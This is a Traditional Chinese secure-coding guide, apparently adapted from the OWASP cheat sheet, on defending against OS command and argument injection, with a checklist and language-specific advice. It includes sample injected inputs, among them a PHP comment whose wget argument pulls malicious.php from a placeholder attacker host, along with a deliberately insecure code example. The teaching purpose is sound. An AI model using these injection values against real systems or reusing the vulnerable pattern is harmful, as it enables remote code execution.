---
title_zh: 作業系統指令注入防禦
category: injection
level: 中級
summary: 防止攻擊者把惡意指令或參數塞進你的程式所呼叫的系統指令。
---

## 一句話重點

盡量不要呼叫系統指令；非用不可就參數化並嚴格驗證。

## 白話解釋

想像你打電話叫外送：「我要一份炒飯」。如果店員會把你說的整句話原封不動照著做，你說「炒飯，順便把收銀機的錢給我」，他也照辦，那就出事了。作業系統指令注入（OS Command Injection）就是這樣：程式用外部輸入組合出一條系統指令，卻沒有處理輸入中的特殊符號，結果攻擊者能改變指令原意。

例如本來要執行 `calc`，攻擊者輸入 `calc & echo "test"`，系統就會執行兩件事。若程式還以高權限執行，傷害更大，攻擊者可能讀取檔案、安裝後門，甚至接管整台伺服器。

另一個容易忽略的是參數注入（Argument Injection）：就算你擋掉了 `&`、`|`、`;`，攻擊者仍可以送 `--help` 或其他選項，改變指令行為。原文提醒，每一個指令注入同時也是參數注入；依指令不同，影響從資訊洩漏到遠端程式碼執行都有可能。

## 核心觀念

- **首選：不要直接呼叫系統指令**：用語言內建函式或函式庫，例如用 `mkdir()` 取代 `system("mkdir /dir_name")`，因為函式只能做它該做的事。
- **次選：跳脫特殊字元**：例如 PHP 的 `escapeshellarg()` 會把輸入包在單引號內，視為單一參數；但攻擊者仍可傳入一個參數。
- **參數化加輸入驗證**：非呼叫不可時，用結構化機制讓資料與指令分離，再驗證。
- **指令與參數都要驗證**：指令要對照允許清單；參數用白名單或限制字元與長度的正規表示式（例如 `^[a-z0-9]{3,10}$`），且不能包含元字元與空白。
- **用 `--` 結束選項解析**：支援的指令可用，但它不代表一切安全，例如 curl 的後續參數仍是 URL，要只傳一個已驗證的 URL，並用 `--globoff`；目的地驗證還要有 SSRF 防護。
- **最小權限**：應用程式以所需最低權限執行，並盡量建立專用於單一任務的隔離帳號。
- **語言對應做法**：Java 用 `ProcessBuilder` 並把程式與各參數分開（`Runtime.exec(String)` 自 Java 18 起已棄用）；.NET 設 `UseShellExecute = false`，用 `ArgumentList` 分別加參數，且不把不可信輸入交給 `cmd.exe`、`powershell.exe`、`sh -c`；PHP 優先用 `escapeshellarg()` 而非 `escapeshellcmd()`。
- **硬編碼**：指令本身與必要旗標寫死在程式裡，不讓使用者選擇。

## 實際例子

情境：網站提供「下載遠端檔案」功能，用 `wget` 實作。

```php
// ❌ 不安全：escapeshellcmd 仍允許額外參數
$url = $_GET['url'];
system(escapeshellcmd('wget --directory-prefix=..\temp ' . $url));
// 攻擊者送 --directory-prefix=. http://attacker.com/malicious.php
// 就能覆寫下載目錄，進而執行遠端程式碼

// ✅ 較安全：escapeshellarg 讓整個輸入成為單一參數
$url = $_GET['url'];
system('wget --directory-prefix=..\temp ' . escapeshellarg($url));
```

更好的作法是直接用語言內建的 HTTP 函式庫下載，完全不呼叫 `wget`，並驗證網址。

## 自我檢查清單

- [ ] 能否用語言內建函式取代呼叫系統指令？
- [ ] 若必須呼叫指令，是否使用不經過 shell 的方式（如 `ProcessBuilder`、`ArgumentList`）？
- [ ] 指令本身是否寫死，且與使用者輸入分離？
- [ ] 每個參數是否都經過白名單驗證，而不只是跳脫？
- [ ] 是否避免把不可信輸入交給 `cmd.exe`、`powershell.exe`、`sh -c`？
- [ ] 是否考慮到參數注入（如以 `-` 或 `--` 開頭的輸入）？
- [ ] 應用程式是否以最低權限，甚至專用隔離帳號執行？

## 常見誤解

- **誤解**：把 `&`、`|`、`;` 跳脫掉就安全了。
  **事實**：攻擊者仍可注入額外的選項（參數注入），例如 `--help` 或覆寫某個旗標。
- **誤解**：Java 的 `Runtime.exec` 和 C 的 `system` 一樣會經過 shell。
  **事實**：`Runtime.exec(String)` 不會呼叫 shell，但會用空白切分字串，使含空白的輸入被切成多個參數，一樣可能出事。
- **誤解**：把參數分開傳就等於做了驗證。
  **事實**：分開參數不能取代驗證，仍要驗證每個值。

## 延伸閱讀

- [輸入驗證](Input_Validation_Cheat_Sheet.md)
- [伺服器端請求偽造防禦（SSRF）](Server_Side_Request_Forgery_Prevention_Cheat_Sheet.md)
- [SQL 注入防範](SQL_Injection_Prevention_Cheat_Sheet.md)
